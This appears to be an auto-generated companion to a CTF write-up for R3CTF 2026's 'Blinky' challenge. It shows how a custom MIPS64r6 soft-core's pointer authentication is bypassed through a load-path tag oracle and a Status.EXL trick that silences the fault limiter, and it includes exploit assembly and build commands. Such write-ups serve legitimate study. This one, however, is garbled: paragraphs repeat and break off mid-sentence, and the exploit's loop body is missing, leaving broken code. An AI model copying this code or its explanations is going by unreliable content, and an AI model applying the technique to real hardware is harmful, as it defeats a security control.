# Blinky

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-25DC3685E9338341`
> Repository: hax1ng/r3ctf-2026-writeups
> Original path: misc/Blinky.md
> Source: https://github.com/hax1ng/r3ctf-2026-writeups/blob/9fba9f3c4edbdf007c3b05ae0144795728fbf69e/misc/Blinky.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

A MIPS64r6 soft-core CPU uses Pointer Authentication (PAC) to guard kernel entry — you need a correctly-tagged pointer to JR into the kernel. The data-load path reuses the exact same PAC verification as the JR gate, so a tagged ld instruction is a tag-validity oracle. Setting Status.EXL=1 via mtc0 silences the fault rate-limiter, letting us brute-force all 256 possible tag bytes for free. Once we know the tag, one jr delivers us to the kernel flag routine.

## Concept

A MIPS64r6 soft-core CPU uses Pointer Authentication (PAC) to guard kernel entry — you need a correctly-tagged pointer to JR into the kernel. The data-load path reuses the exact same PAC verification as the JR gate, so a tagged ld instruction is a tag-validity oracle. Setting Status.EXL=1 via mtc0 silences the fault rate-limiter, letting us brute-force all 256 possible tag bytes for free. Once we know the tag, one jr delivers us to the kernel flag routine.

## Objective

Reproduce the documented solution for Blinky and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- What We're Given
- Initial Recon
- The Load Oracle
- Beating the Rate Limiter: Setting EXL=1

## Tools

curl, docker

## Phases

### analysis: What We're Given

The challenge hands us the full SystemVerilog RTL of a custom MIPS64r6 SoC, a pre-built Verilator simulator (SOC_run_sim), and a Docker build environment. The pitch: A silicon startup ships a "secure by construction" soft-core. The flag routine is at a fixed, publicly documented kernel address (0x2030). They'll boot whatever user-mode code you send them. They believe the PAC system makes the address irrelevant. They shipped you the RTL. They think that's safe. Our job is to submit a memory.mem u

Documented artifact:
0x0c            entry point (eret target — our code starts here)
0x00            user exception vector (we own this)
0x2030          kernel flag routine (the win condition)
0x20000010      stdout MMIO (write bytes here to print)
0x20000000      cycle counter MMIO (read for timing)

### recon: Initial Recon

First we need to understand what PAC even is here. Pointer Authentication is a technique originally from ARM (AArch64) where secret-key MACs are stored in the unused high bits of a pointer. Before doing a sensitive operation (like an indirect jump), hardware recomputes the expected MAC and faults if it doesn't match. The idea is that even if an attacker controls data memory, they can't forge a valid tagged pointer without knowing the key. In this challenge, pointer layout is: The tag is computed

Documented artifact:
63       56 55                                           0
+-----------+-----------------------------------------------+
|  PAC tag  |          kernel virtual address               |
+-----------+-----------------------------------------------+
      8 bits                  56 bits

jr_ptr = (tag << 56) | VA

### analysis: The Load Oracle

Reading core_EX.sv, we find a second PAC verification instance that nobody mentioned in the marketing materials: If we do ld $t3, 0($ptr) where $ptr has nonzero bits in the top 8 bits, the hardware treats it as a PAC-gated load. It authenticates those tag bits against the same key and modifier as the JR gate. If the tag is right: The load redirects to PROBE_ADDR (0x1000) and reads whatever is at that user-space address No fault If the tag is wrong: The load becomes NO_LOAD — the destination regi

Documented artifact:
// A load whose address register carries a non-zero PAC tag in bits
// [63:64-TAG_BITS] is authenticated against pac_key (PRF over the
// stripped VA); it never dereferences the authenticated (kernel) VA.
//   * good tag -> load proceeds to the USER line PAC_PROBE_ADDR; no fault.
//   * bad tag  -> NO_LOAD (no cache access) + a deferred PAC fault (cp0 exc 0x10)

### analysis: Beating the Rate Limiter: Setting EXL=1

We have an oracle, but using it naively means every wrong guess commits a fault. The first wrong guess would lock us out permanently (PAC_FAULT_LIMIT=1). We need all 255 bad-tag probes to be *silent*. Here's the key. From cp0.sv: The rate limiter only counts committed faults. A fault commits by going through takenHandler. And takenHandler is gated on !EXL — where EXL is bit 1 of the MIPS Status register. EXL (Exception Level) is the MIPS "we are currently handling an exception" bit. When EXL=1,

Documented artifact:
takenHandler = (takenInterrupt || takenException) && (!status_reg[1]);  // EXL = 0
committed_pac_fault = takenHandler && (next_exc_code == 5'h10);

### analysis: Beating the Rate Limiter: Setting EXL=1 (command 2)

We have an oracle, but using it naively means every wrong guess commits a fault. The first wrong guess would lock us out permanently (PAC_FAULT_LIMIT=1). We need all 255 bad-tag probes to be *silent*. Here's the key. From cp0.sv: The rate limiter only counts committed faults. A fault commits by going through takenHandler. And takenHandler is gated on !EXL — where EXL is bit 1 of the MIPS Status register. EXL (Exception Level) is the MIPS "we are currently handling an exception" bit. When EXL=1,

Documented artifact:
register #(32) user_status_reg (
    user_status,
    wr_data[31:0],
    clock,
    MTC0 && (regnum == STATUS_REGISTER) && (sel == 0),
    reset
);

### exploitation: Building the Exploit

Here's the full exploit as MIPS64r6 assembly. It's short enough to go inline: Step by step: 1. mtc0 $t0, $12 with bit 1 set writes EXL=1 into the Status register. The ehb (Execution Hazard Barrier) ensures the CP0 write is visible before the next instruction uses it — without this, the processor might execute a few instructions before the write takes effect. 2. We pre-load a sentinel value into $s1. This needs to exactly match the .dword sitting at 0x1000 in our image. One gotcha here: we tried

```asm
.set noreorder
    .section .boot, "ax"
    .balign 4
    .org 0x0
_uexc:
    j    _uexc                     # 0x00: user exception vector (spin if anything
    nop                            #       unexpected fires -- shouldn't happen)
    .org 0x0c
__start:                           # 0x0c: eret target, we start here
    li     $t9, 0x20000010         # stdout MMIO (not used here, but handy)
    li     $t0, 0x2                # Status.EXL = 1 (bit 1)
    mtc0   $t0, $12                # write Status register -- suppresses fault commits
    ehb                            # execution hazard barrier (CP0 write takes effect)
    dli    $s1, 0xcafebabe0000abcd # our sentinel value (matches the .dword below)
    dli    $s2, 0x2030             # kernel VA we want to authenticate
    li     $s0, 1                  # tag guess starts at 1

loop:
    dsll   $t2, $s0, 56            # ptr = (guess  tag must be 0

found:
    dsll   $t2, $s0, 56            # forge the authenticated pointer
    or     $t2, $t2, $s2
    jr     $t2                     # jump to (tag<<56)|0x2030 -- PAC gate passes
    nop
h:
    j    h                         # never reached (kernel handles exit)
    nop

    .balign 8
    .org 0x1000                    # PROBE_ADDR -- what a good-tag load reads
    .dword 0xcafebabe0000abcd      # static sentinel, pre-loaded before our code runs
```

### exploitation: Building the Exploit (command 2)

Here's the full exploit as MIPS64r6 assembly. It's short enough to go inline: Step by step: 1. mtc0 $t0, $12 with bit 1 set writes EXL=1 into the Status register. The ehb (Execution Hazard Barrier) ensures the CP0 write is visible before the next instruction uses it — without this, the processor might execute a few instructions before the write takes effect. 2. We pre-load a sentinel value into $s1. This needs to exactly match the .dword sitting at 0x1000 in our image. One gotcha here: we tried

```bash
docker build -t blinky-build .
docker run --rm -v "$PWD:<REDACTED_SECRET>" blinky-build exploit.s
# -> exploit.bin, exploit.mem
```

### exploitation: Building the Exploit (command 3)

Here's the full exploit as MIPS64r6 assembly. It's short enough to go inline: Step by step: 1. mtc0 $t0, $12 with bit 1 set writes EXL=1 into the Status register. The ehb (Execution Hazard Barrier) ensures the CP0 write is visible before the next instruction uses it — without this, the processor might execute a few instructions before the write takes effect. 2. We pre-load a sentinel value into $s1. This needs to exactly match the .dword sitting at 0x1000 in our image. One gotcha here: we tried

```bash
./run_local.sh exploit.mem
# local key is fixed (0x0123456789abcdef), tag=0xe5, should print <REDACTED_FLAG>
```

### analysis: Running It

Local run with the example kernel (fixed key 0x0123456789abcdef, correct tag is 0xe5): The exploit probes tags 1 through 228 (0xe4), gets NO_LOAD for each, then hits tag=0xe5 which returns the sentinel, then jumps into the kernel. Against the server the loop still runs but lands on whatever 8-bit value PRF(0x2030, 0, random_key) produces — and prints the real flag. We validated this against 6 additional patched keys (expected tags 0xaf, 0x4b, 0x8b, 0x04, 0xeb, 0xbe) plus a tag=0 edge case. All r

```bash
./run_local.sh exploit.mem
<REDACTED_FLAG>
```

**Expected:** returns the sentinel, then jumps into the kernel.

## Lessons Learned

- Whenever a hardware security mechanism reuses a verification operation for a secondary purpose, that secondary operation is an oracle — even if the "signing" instruction is absent.
- Here, the PAC-gated load uses the exact same PRF call as the JR gate.
- The designers protected the JR path but gave away its key validity check for free through the load path.
- Hardware fault rate-limiters only count *committed* faults.
- A fault commits through the normal synchronous-exception machinery, which in MIPS is gated on !EXL.
- If you can set EXL=1 before the faulting operation, the fault is silently swallowed.

## Source

- Repository: `hax1ng/r3ctf-2026-writeups`
- Path: `misc/Blinky.md`
- Commit: `9fba9f3c4edbdf007c3b05ae0144795728fbf69e`
- URL: https://github.com/hax1ng/r3ctf-2026-writeups/blob/9fba9f3c4edbdf007c3b05ae0144795728fbf69e/misc/Blinky.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
